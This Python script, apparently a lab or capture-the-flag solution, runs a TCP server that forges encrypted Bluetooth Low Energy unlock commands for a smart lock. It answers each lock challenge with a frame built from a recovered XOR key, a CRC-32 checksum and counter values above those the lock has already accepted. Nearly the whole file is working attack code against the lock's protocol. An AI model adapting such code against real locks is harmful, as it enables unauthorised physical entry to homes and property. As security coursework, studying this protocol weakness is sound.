import socket
import struct
import zlib
import itertools

# TCP server configuration
HOST = "0.0.0.0"
PORT = 9101

# XOR key recovered from the BLE communication analysis
KEY = bytes.fromhex("139d53cbe5f004eb3b8b9e")

# BLE characteristic handles
CHALLENGE_HANDLE = 0x0012
COMMAND_HANDLE = 0x0015
STATUS_HANDLE = 0x0017

# Opcode used to unlock the smart lock
OPCODE_UNLOCK = 0x01

# The lock has already seen counters up to 719
# Start from 720 to avoid reusing previous counter values
counter_gen = itertools.count(720)


def build_frame(opcode: int, counter: int, challenge: bytes) -> bytes:
    # Build the frame with opcode, counter and 4-byte challenge
    plaintext = bytes([opcode]) + struct.pack("<H", counter) + challenge
    crc = zlib.crc32(plaintext) & 0xFFFFFFFF # Calculate the CRC-32 checksum of the frame data
    plaintext += struct.pack("<I", crc) # Append the CRC-32 checksum in little-endian format
    return bytes(b ^ k for b, k in zip(plaintext, KEY)) # Apply XOR encryption using the recovered key


def handle_connection(conn, addr):
    # Process messages received from the TCP connection
    with conn:
        rf = conn.makefile("r")
        wf = conn.makefile("w")
        for line in rf:
            msg = line.strip()
            # Ignore empty messages
            if not msg:
                continue
            # Parse the command, BLE handle and hexadecimal value
            parts = msg.split()
            if len(parts) != 3:
                continue
            cmd, handle_s, value = parts
            try:
                handle = int(handle_s, 16)
            except ValueError:
                continue

            if cmd == "NOTIFY" and handle == CHALLENGE_HANDLE:
                # Decode the challenge received from the smart lock
                challenge = bytes.fromhex(value)
                counter = next(counter_gen) # Generate a new counter for each unlock command
                frame = build_frame(OPCODE_UNLOCK, counter, challenge) # Build the encrypted unlock frame
                reply = f"WRITE 0x{COMMAND_HANDLE:04X} {frame.hex()}"  # Send the unlock command to the BLE command handle
                print("TX:", reply, flush=True)
                wf.write(reply + "\n")
                wf.flush()
            elif cmd == "NOTIFY" and handle == STATUS_HANDLE: # Display the status notification returned by the lock
                print("Status:", value, flush=True)


def main():
    # Create a TCP server to communicate with the lab checker
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as server:
        server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server.bind((HOST, PORT))
        server.listen(5)
        print(f"In ascolto su {HOST}:{PORT}", flush=True)
        # Accept and process incoming TCP connections
        while True:
            conn, addr = server.accept()
            try:
                handle_connection(conn, addr)
            except (BrokenPipeError, ConnectionResetError, OSError) as e:
                print("Errore:", e, flush=True)


if __name__ == "__main__":
    main()